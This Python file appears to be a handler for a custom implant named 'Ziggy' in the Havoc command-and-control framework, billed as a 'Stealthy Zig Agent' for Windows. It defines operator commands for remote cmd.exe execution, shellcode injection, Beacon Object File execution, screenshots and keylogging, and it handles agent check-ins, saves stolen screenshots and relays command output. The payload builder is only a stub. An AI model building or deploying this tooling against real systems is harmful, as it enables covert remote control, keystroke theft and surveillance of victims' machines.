from base64 import b64decode
import json
import struct
from havoc.service import HavocService
from havoc.agent import *
import os 
import time

# Standard Havoc Command IDs
COMMAND_REGISTER         = 0x100
COMMAND_GET_JOB          = 0x101
COMMAND_NO_JOB           = 0x102

# Agent Control (0x01 - 0x0F)
COMMAND_SLEEP            = 0x01
COMMAND_EXIT             = 0x02 # SYS_DIE
COMMAND_INFO             = 0x03 # SYS_INFO

# Process (0x10 - 0x1F)
COMMAND_PROC_LIST        = 0x10
COMMAND_PROC_KILL        = 0x11
COMMAND_SHELL            = 0x12 # PROC_SPAWN

# Injection & Tasking (0x30 - 0x3F)
COMMAND_INJ_SHELLCODE    = 0x30
COMMAND_INJ_BOF          = 0x32

# Post-Exploitation (0x40 - 0x4F)
COMMAND_PEX_SCREENSHOT   = 0x40
COMMAND_PEX_KEYLOG       = 0x41

COMMAND_OUTPUT           = 0x200

# ====================
# ===== Commands =====
# ====================

class CommandShell(Command):
    CommandId = COMMAND_SHELL
    Name = "shell"
    Description = "executes commands via cmd.exe"
    Help = "shell [command]"
    NeedAdmin = False
    Params = [
        CommandParam(name="commands", is_file_path=False, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId) # 4 bytes ID
        Task.add_data(arguments['commands']) # [4 bytes Len][Data]
        return Task.buffer

class CommandExit(Command):
    CommandId   = COMMAND_EXIT
    Name        = "exit"
    Description = "terminates the agent"
    Help        = ""
    NeedAdmin   = False
    Mitr        = []
    Params      = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data("goodbye")
        return Task.buffer

class CommandProcList(Command):
    CommandId  = COMMAND_PROC_LIST
    Name = "ps"
    Description = "list running processes"
    Help = ""
    NeedAdmin = False
    Mitr = []
    Params = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data("")
        return Task.buffer

class CommandInject(Command):
    CommandId   = COMMAND_INJ_SHELLCODE
    Name = "inject"
    Description = "inject shellcode into a process"
    Help = "inject [path_to_bin]"
    NeedAdmin = False
    Params = [
        CommandParam(name="shellcode", is_file_path=True, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data(arguments['shellcode'])
        return Task.buffer

class CommandBof(Command):
    CommandId   = COMMAND_INJ_BOF
    Name = "bof"
    Description = "execute a Beacon Object File"
    Help = "bof [path_to_o]"
    NeedAdmin = False
    Params = [
        CommandParam(name="bof_file", is_file_path=True, is_optional=False)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data(arguments['bof_file'])
        return Task.buffer

class CommandScreenshot(Command):
    CommandId   = COMMAND_PEX_SCREENSHOT
    Name = "screenshot"
    Description = "take a screenshot"
    Help = ""
    NeedAdmin = False
    Mitr = []
    Params = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        Task.add_data("")
        return Task.buffer

class CommandKeylog(Command):
    CommandId   = COMMAND_PEX_KEYLOG
    Name = "keylog"
    Description = "start keylogger"
    Help = "keylog [duration_seconds]"
    NeedAdmin = False
    Params = [
        CommandParam(name="duration", is_file_path=False, is_optional=True)
    ]
    Mitr = []

    def job_generate(self, arguments: dict) -> bytes:
        Task = Packer()
        Task.add_int(self.CommandId)
        duration = arguments.get('duration', '30')
        Task.add_data(duration)
        return Task.buffer

# =======================
# ===== Agent Class =====
# =======================
class ZigAgent(AgentType):
    Name = "Ziggy"
    Author = "@codex_tf2 @ Al130 & Gemini"
    Version = "0.3"
    Description = "Stealthy Zig 0.16.0 Agent"
    MagicValue = 0x41414141

    Arch = ["x64"]
    Formats = [
        {"Name": "Windows DLL", "Extension": "dll"},
        {"Name": "Windows EXE", "Extension": "exe"}
    ]

    BuildingConfig = {
        "Sleep": "5",
        "Jitter": "10"
    }

    Commands = [
        CommandShell(),
        CommandProcList(),
        CommandInject(),
        CommandBof(),
        CommandScreenshot(),
        CommandKeylog(),
        CommandExit(),
    ]

    def generate(self, config: dict) -> None:
        self.builder_send_message(config['ClientID'], "Info", "Building Zig Agent...")
        self.builder_send_payload(config['ClientID'], self.Name + ".dll", b"STUB_DATA")

    def response(self, response: dict) -> bytes:
        agent_header = response["AgentHeader"]
        agent_response = b64decode(response["Response"])
        agentjson = json.loads(agent_response)
        
        AgentID = response["AgentHeader"]["AgentID"]
        
        # Base64 decode the inner data field
        inner_data = b64decode(agentjson["data"]) if agentjson["data"] else b""

        if agentjson["task"] == "register":
            print(f"[*] Registering Zig Agent: {AgentID}")
            self.register(agent_header, json.loads(inner_data))
            self.console_message(AgentID, "Good", f"Zig agent {AgentID} registered", "")
            return b'registered'
            
        elif agentjson["task"] == "gettask":
            if len(inner_data) > 0:
                print(f"[*] Received {len(inner_data)} bytes from Agent {AgentID}")
                
                # Check for BMP signature (BM) - may not be at index 0 if concatenated
                bmp_offset = inner_data.find(b'BM')
                
                if bmp_offset != -1 and len(inner_data) > bmp_offset + 54:
                    # Likely a screenshot
                    ts = int(time.time())
                    filename = f"screenshot_{AgentID}_{ts}.bmp"
                    
                    # If there was text before the BMP, log it first
                    if bmp_offset > 0:
                        pre_text = inner_data[:bmp_offset].decode('utf-8', 'ignore').strip()
                        if pre_text:
                            self.console_message(AgentID, "Good", "Received Output:", pre_text)

                    # Save the BMP data
                    filepath = os.path.join(os.getcwd(), filename)
                    with open(filepath, "wb") as f:
                        f.write(inner_data[bmp_offset:])
                    
                    print(f"[+] Screenshot saved to: {filepath}")
                    self.console_message(AgentID, "Good", f"Screenshot saved to {filename} ({len(inner_data)-bmp_offset} bytes)", "")
                else:
                    # Regular text output
                    try:
                        text_output = inner_data.decode('utf-8', 'ignore')
                        self.console_message(AgentID, "Good", "Received Output:", text_output)
                    except Exception as e:
                        print(f"[!] Error decoding text output: {e}")
                        self.console_message(AgentID, "Error", "Failed to decode output", str(e))
            
            return self.get_task_queue(response["Agent"])

def main():
    agent = ZigAgent()
    print("[*] Connecting to Havoc service api")
    havoc_service = HavocService(
        endpoint="wss://127.0.0.1:40056/service-endpoint",
        password="service-password"
    )
    havoc_service.register_agent(agent)

if __name__ == '__main__':
    main()
